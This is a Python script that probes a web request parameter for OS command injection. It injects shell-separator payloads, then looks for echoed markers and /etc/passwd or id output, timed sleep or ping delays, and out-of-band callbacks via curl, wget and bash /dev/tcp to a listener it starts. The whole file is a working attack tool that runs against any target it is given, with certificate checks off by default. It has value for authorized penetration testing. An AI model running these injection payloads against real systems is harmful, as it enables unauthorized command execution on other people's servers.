#!/usr/bin/env python3
import argparse
import http.server
import json
import re
import secrets
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

ID_OUTPUT = re.compile(r"uid=\d+\([^\n)]{1,64}\)\s+gid=\d+|root:x:0:0|root:\*:0:0")
SH_TECHNIQUES = [("semicolon", ";{cmd}"), ("pipe", "|{cmd}"), ("and", "&&{cmd}"), ("or", "||{cmd}"),
                 ("backtick", "`{cmd}`"), ("dollar", "$({cmd})"), ("newline", "\n{cmd}")]
CMD_TECHNIQUES = [("amp", "&{cmd}"), ("pipe", "|{cmd}"), ("and", "&&{cmd}"), ("or", "||{cmd}")]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def context(verify):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


def send(method, url, headers, body, timeout, verify):
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=context(verify)))
    request = urllib.request.Request(url, data=body if method != "GET" else None, headers=dict(headers), method=method)
    started = time.time()
    try:
        with opener.open(request, timeout=timeout) as response:
            return response.status, response.read(), time.time() - started
    except urllib.error.HTTPError as error:
        return error.code, error.read(), time.time() - started
    except (urllib.error.URLError, socket.timeout, TimeoutError, ConnectionError) as error:
        return 0, str(error).encode(), time.time() - started


def read_request(path):
    with open(path, encoding="utf-8", errors="replace", newline="") as handle:
        raw = handle.read().replace("\r\n", "\n")
    head, _, body = raw.partition("\n\n")
    lines = head.split("\n")
    method, target = lines[0].split(" ")[:2]
    headers = []
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers.append((name.strip(), value.strip()))
    host = next((value for name, value in headers if name.lower() == "host"), "")
    scheme = "https" if target.startswith("https://") or host.endswith(":443") else "http"
    url = target if target.startswith("http") else "%s://%s%s" % (scheme, host, target)
    return method.upper(), url, headers, body.rstrip("\n").encode()


def param_request(url, name, method, data, value):
    quoted = urllib.parse.quote_plus(value)
    if method == "GET":
        parts = urllib.parse.urlsplit(url)
        pairs = [pair for pair in parts.query.split("&") if pair and not pair.startswith(name + "=")]
        pairs.append("%s=%s" % (name, quoted))
        return method, urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "&".join(pairs), "")), [], b""
    pairs = [pair for pair in (data or "").split("&") if pair and not pair.startswith(name + "=")]
    pairs.append("%s=%s" % (name, quoted))
    return method, url, [("Content-Type", "application/x-www-form-urlencoded")], "&".join(pairs).encode()


def fill(method, url, headers, body, payload):
    encoded = urllib.parse.quote(payload, safe="")
    url = url.replace("{payload}", encoded).replace("{payload_form}", urllib.parse.quote_plus(payload))
    headers = [(name, value.replace("{payload}", encoded)) for name, value in headers]
    text = body.decode("utf-8", errors="replace")
    text = text.replace("{payload}", payload).replace("{payload_form}", urllib.parse.quote_plus(payload))
    text = text.replace("{payload_json}", json.dumps(payload)[1:-1])
    return method, url, headers, text.encode()


class Listener:
    def __init__(self, port):
        self.hits = []
        handler = type("Handler", (http.server.BaseHTTPRequestHandler,), {
            "do_GET": lambda self: (self.hits.append(self.path), self.send_response(200), self.end_headers(), self.wfile.write(b"ok")),
            "log_message": lambda self, fmt, *args: None})
        handler.hits = self.hits
        self.server = http.server.ThreadingHTTPServer(("0.0.0.0", port), handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()


def local_ip(host):
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((host, 80))
        return probe.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        probe.close()


parser = argparse.ArgumentParser(description="Probe a parameter for OS command injection: output markers that survive reflection, time delays with controls "
                                             "and optional callbacks to a listener this script starts.")
source = parser.add_mutually_exclusive_group(required=True)
source.add_argument("--request-file", help="raw request; {payload} marks the injection point ({payload} is URL-encoded in the path, raw in the body, "
                                           "{payload_form} form-encodes, {payload_json} escapes for JSON)")
source.add_argument("--url", help="target URL used with --param")
parser.add_argument("--param", help="query or form parameter replaced with the payload")
parser.add_argument("--method", default="GET", choices=["GET", "POST"])
parser.add_argument("--data", help="form body for POST with --url")
parser.add_argument("--base", help="legitimate value placed before every payload (default: the placeholder position already holds it)")
parser.add_argument("--shell", default="sh", choices=["sh", "cmd"], help="command syntax of the target (default sh)")
parser.add_argument("--sleep", type=int, default=5, help="seconds for the time-based payloads (default 5)")
parser.add_argument("--listen", type=int, help="port for a callback listener started by this script; adds curl and wget callback payloads")
parser.add_argument("--set", default="output,time", help="comma separated test sets: output, time, callback (default output,time)")
parser.add_argument("--skip", help="comma separated technique names to skip")
parser.add_argument("--verify", action="store_true", help="enforce TLS certificate checks")
parser.add_argument("--timeout", type=float, default=15)
parser.add_argument("--delay", type=float, default=0.2, help="seconds between requests")
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()

if args.request_file:
    method, url, headers, body = read_request(args.request_file)
    build = lambda payload: fill(method, url, headers, body, (args.base or "") + payload)
else:
    if not args.param:
        print("cmdi_probe: --url needs --param")
        sys.exit(2)
    host = urllib.parse.urlsplit(args.url).hostname or "127.0.0.1"
    build = lambda payload: param_request(args.url, args.param, args.method, args.data, (args.base or "") + payload)
    url = args.url
sets = set(item for item in args.set.split(",") if item)
skipped = set(item for item in (args.skip or "").split(",") if item)
techniques = CMD_TECHNIQUES if args.shell == "cmd" else SH_TECHNIQUES
nonce = secrets.token_hex(5)
marker = "CMDI" + nonce
timeout = args.timeout + args.sleep

report = {"target": url, "marker": marker, "results": [], "findings": []}
status, text, elapsed = send(*build(""), timeout=timeout, verify=args.verify)
baseline = (status, text, elapsed)
if not baseline[1]:
    print("cmdi_probe: the baseline request failed: %s" % status)
    sys.exit(2)


def attempt(name, payload):
    time.sleep(args.delay)
    return name, payload, send(*build(payload), timeout=timeout, verify=args.verify)


if "output" in sets:
    command = "echo %COMSPEC%" if args.shell == "cmd" else 'echo CM""DI' + nonce
    for name, template in techniques:
        if name in skipped:
            continue
        name, payload, (status, text, elapsed) = attempt(name, template.format(cmd=command))
        text_lower = text.decode("utf-8", errors="replace")
        observed = (marker in text_lower and marker not in baseline[1].decode("utf-8", errors="replace")) or (
            args.shell == "cmd" and "cmd.exe" in text_lower.lower() and "cmd.exe" not in baseline[1].decode("utf-8", errors="replace").lower())
        entry = {"technique": name, "set": "output", "payload": payload, "status": status, "ms": int(elapsed * 1000), "executed": bool(observed)}
        match = ID_OUTPUT.search(text_lower) if not observed and not ID_OUTPUT.search(baseline[1].decode("utf-8", errors="replace").lower()) else None
        if match:
            entry["evidence"] = match.group(0)
            entry["executed"] = True
        report["results"].append(entry)
        if entry["executed"]:
            report["findings"].append("%s: command executed through %r (output marker observed, status %s)" % (name, payload, status))
if "time" in sets:
    for name, template in techniques:
        if name in skipped:
            continue
        control_name, _, control = attempt(name, template.format(cmd="true" if args.shell == "sh" else "rem"))
        sleeper = "sleep %d" % args.sleep if args.shell == "sh" else "ping -n %d 127.0.0.1" % (args.sleep + 1)
        name, payload, (status, text, elapsed) = attempt(name, template.format(cmd=sleeper))
        delayed = elapsed >= args.sleep * 0.8 and control[2] < args.sleep * 0.5 and baseline[2] < args.sleep * 0.5
        entry = {"technique": name, "set": "time", "payload": payload, "status": status, "ms": int(elapsed * 1000), "control_ms": int(control[2] * 1000),
                 "delayed": bool(delayed)}
        if delayed:
            _, _, again = attempt(name, payload)
            entry["repeat_ms"] = int(again[2] * 1000)
            entry["confirmed"] = again[2] >= args.sleep * 0.8
        report["results"].append(entry)
        if entry.get("confirmed"):
            report["findings"].append("%s: response delayed by %ds after %r, reproduced twice (blind command execution)" % (name, args.sleep, payload))
if "callback" in sets and args.listen:
    listener = Listener(args.listen)
    address = local_ip(host)
    callback = "http://%s:%d/" % (address, args.listen)
    for name, template in techniques:
        if name in skipped:
            continue
        tag = "cmdi-" + name + "-" + nonce
        target = callback + tag
        if args.shell == "sh":
            command = ("{ curl -s -m 4 %s || wget -q -O- -T 4 %s || python3 -c \"import urllib.request;urllib.request.urlopen('%s',timeout=4)\" "
                       "|| bash -c \"exec 3<>/dev/tcp/%s/%d;printf 'GET /%s HTTP/1.0\\r\\n\\r\\n' >&3\"; }") % (
                target, target, target, address, args.listen, tag)
        else:
            command = "curl -s -m 4 %s" % target
        name, payload, (status, text, elapsed) = attempt(name, template.format(cmd=command))
    deadline = time.time() + 6
    while time.time() < deadline:
        if any(tag in hit for hit in listener.hits):
            break
        time.sleep(0.3)
    listener.close()
    for name, _ in techniques:
        hit = next((hit for hit in listener.hits if "cmdi-" + name + "-" + nonce in hit), None)
        report["results"].append({"technique": name, "set": "callback", "hit": hit})
        if hit:
            report["findings"].append("%s: callback %s received from the target (out-of-band command execution)" % (name, hit))
if not report["findings"]:
    report["findings"].append("no command execution observed with %d payloads" % len(report["results"]))

if args.json:
    print(json.dumps(report, indent=2))
else:
    print("command injection probe: %s (baseline %s in %dms)" % (url, baseline[0], int(baseline[2] * 1000)))
    for entry in report["results"]:
        if entry["set"] == "callback":
            print("  %-10s callback  %s" % (entry["technique"], "HIT " + entry["hit"] if entry["hit"] else "no callback"))
        elif entry["set"] == "time":
            print("  %-10s time      %5dms (control %5dms)%s %s" % (entry["technique"], entry["ms"], entry["control_ms"], "",
                                                                     "DELAYED" if entry["delayed"] else ""))
        else:
            print("  %-10s output    %s %s" % (entry["technique"], entry["status"], "EXECUTED" if entry["executed"] else ""))
    print("findings:")
    for finding in report["findings"]:
        print("  - %s" % finding)
